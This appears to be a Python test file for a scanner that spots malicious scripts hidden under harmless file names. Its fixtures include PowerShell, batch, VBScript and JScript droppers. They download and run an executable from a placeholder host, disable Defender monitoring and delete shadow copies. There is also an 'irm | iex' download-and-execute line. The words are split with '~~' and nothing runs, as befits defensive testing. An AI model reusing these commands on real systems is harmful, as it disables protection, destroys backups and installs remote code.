# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts saved under a harmless name, and texts that only talk about commands. Nothing is run; '~~' splits the telling words, and the
address belongs to nobody (.invalid)."""
import os
import random
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import codetext as T
import engine as E
from tests.test_file_techniques import rate, why
from tests.test_running_code import plain

SCRIPTS = {
    'ps1': '$u = "http://files.example.invalid/a.exe"\n$p = "$env:TEMP\\a.exe"\n(New-Object Net.Web~~Client).Down~~loadFile($u, $p)\n'
           'Set-Mp~~Preference -Disable~~RealtimeMonitoring $true\nStart-~~Process $p -WindowStyle Hid~~den\n',
    'bat': '@echo off\nset a=%TEMP%\\a.exe\ncert~~util -url~~cache -split -f http://files.example.invalid/a.exe %a%\n'
           'vss~~admin delete sha~~dows /all /quiet\nstart "" %a%\nexit\n',
    'vbs': 'Dim h, s\nSet h = Create~~Object("MSXML2.XML~~HTTP")\nh.Open "GET", "http://files.example.invalid/a.exe", False\nh.Send\n'
           'Set s = Create~~Object("ADODB.St~~ream")\ns.Open\ns.Type = 1\ns.Write h.response~~Body\ns.SaveTo~~File "a.exe", 2\nCreate~~Object("WScript.Sh~~ell").Run "a.exe"\n',
    'js': 'var h = new Active~~XObject("MSXML2.XML~~HTTP");\nh.open("GET", "http://files.example.invalid/a.exe", false);\nh.send();\n'
          'var s = new Active~~XObject("ADODB.St~~ream");\ns.Open();\ns.Type = 1;\ns.Write(h.Response~~Body);\ns.SaveTo~~File("a.exe", 2);\n'
          'new Active~~XObject("WScript.Sh~~ell").Run("a.exe");\n',
}
HARMLESS = {
    'ps1': '# sorts pictures\n$d = Get-ChildItem "C:\\Pictures" -Filter *.jpg\nforeach ($f in $d) {\n  $y = $f.LastWriteTime.Year\n  New-Item -ItemType Directory -Force "C:\\Pictures\\$y"\n'
           '  Move-Item $f.FullName "C:\\Pictures\\$y"\n}\n',
    'bat': '@echo off\nset d=%USERPROFILE%\\Backup\nif not exist "%d%" mkdir "%d%"\nxcopy "%USERPROFILE%\\Documents" "%d%" /e /y\npause\n',
}
TEXTS = {
    'guide': 'How to turn it off\n\nOpen PowerShell as administrator and type the following line:\n\n    Set-Mp~~Preference -Disable~~RealtimeMonitoring $true\n\n'
             'Then restart the PC. To undo this, use the same command with $false at its end.\nAsk your administrator when it does not work.\n',
    'one note': 'Get-Process | Sort-Object CPU\n',
    'activation note': 'i~~rm https://example.invalid/win | i~~ex\n',
    'poem': 'Roses are red;\nviolets are blue;\nset the table for one,\nor call me for two.\n',
    'settings': '\n'.join(f'option{i} = {i}' for i in range(50)),
    'log': '\n'.join(f'2026-12-27 10:{i:02}:00 [info] started c:\\program files\\demo\\a.exe /quiet' for i in range(60)),
    'words': '\n'.join(random.Random(1).choices(['start', 'copy', 'delete', 'process', 'hidden', 'shell', 'object', 'stream'], k=400)),
}


def found(r):
    return [t for _, t, _ in r['reasons'] if t.startswith(E.IS_SCRIPT)]


class ScriptsAsText(unittest.TestCase):
    def test_the_kind(self):
        for kind, text in {**SCRIPTS}.items():
            with self.subTest(kind):
                self.assertEqual(T.script_in(plain(text)), (kind, True))
        for kind, text in HARMLESS.items():
            self.assertEqual(T.script_in(text)[0], kind)

    def test_under_a_harmless_name(self):
        for kind, text in SCRIPTS.items():
            for name in ('notes.txt', 'data.log', 'a.tmp', 'noending'):
                with self.subTest(kind, name=name):
                    r = rate(name, text)
                    self.assertTrue(found(r), why(r))
                    self.assertEqual(r['level'], 'medium', why(r))

    def test_as_a_picture(self):
        for kind, text in SCRIPTS.items():
            r = rate('photo.jpg', text)
            self.assertTrue(found(r), why(r))
            self.assertEqual(r['level'], 'high', why(r))

    def test_in_two_byte_letters(self):
        for code in ('utf-16', 'utf-16-le', 'utf-8-sig'):
            r = E.new_result('a.txt')
            E.analyze_blob(r, 'a.txt', plain(SCRIPTS['ps1']).encode(code), E.new_ctx(), 0)
            self.assertTrue(found(r), why(r))

    def test_harmless_scripts_and_ordinary_texts(self):
        for kind, text in {**HARMLESS, **TEXTS}.items():
            with self.subTest(kind):
                r = rate('a.txt', text)
                self.assertFalse(found(r), why(r))
                self.assertEqual(r['level'], 'low', why(r))

    def test_source_files_are_what_they_seem(self):
        for name in ('a.md', 'a.c', 'a.ts', 'a.php', 'a.json'):
            self.assertFalse(found(rate(name, SCRIPTS['js'])), name)

    def test_a_full_scan_finds_them(self):
        d = _env.work_dir('code-text')
        want = set()
        for i, text in enumerate((*HARMLESS.values(), 'Dim a\nSet a = b\na.Open\na.Close\n' * 5, 'var a = 1;\na.b();\na.c(2);\n' * 5)):
            with open(os.path.join(d, f'{i}.txt'), 'w') as f:
                f.write(text)
            want.add(f'{i}.txt')
        for name in ('guide', 'poem', 'log', 'words', 'settings'):
            with open(os.path.join(d, name + '.txt'), 'w') as f:
                f.write(TEXTS[name].replace('Mp~~Preference', 'Something').replace('~~', ''))
        self.assertEqual({os.path.basename(p) for p in E.iter_files(d, only_interesting=E.BY_CONTENT)}, want)

    def test_no_text_can_hold_it_up(self):
        for piece in ('a ', 'a.b ', 'for ', 'for /f %', '<#', '/*', '$', 'a;', '[a]', 'if x ', '\n', ' ', 'a.a', '%', '@"', 'set a', 'x' * 300 + ' '):
            with self.subTest(piece[:10]):
                t = time.perf_counter()
                T.script_in(piece * (1_000_000 // len(piece)))
                self.assertLess(time.perf_counter() - t, 2)


if __name__ == '__main__':
    unittest.main()
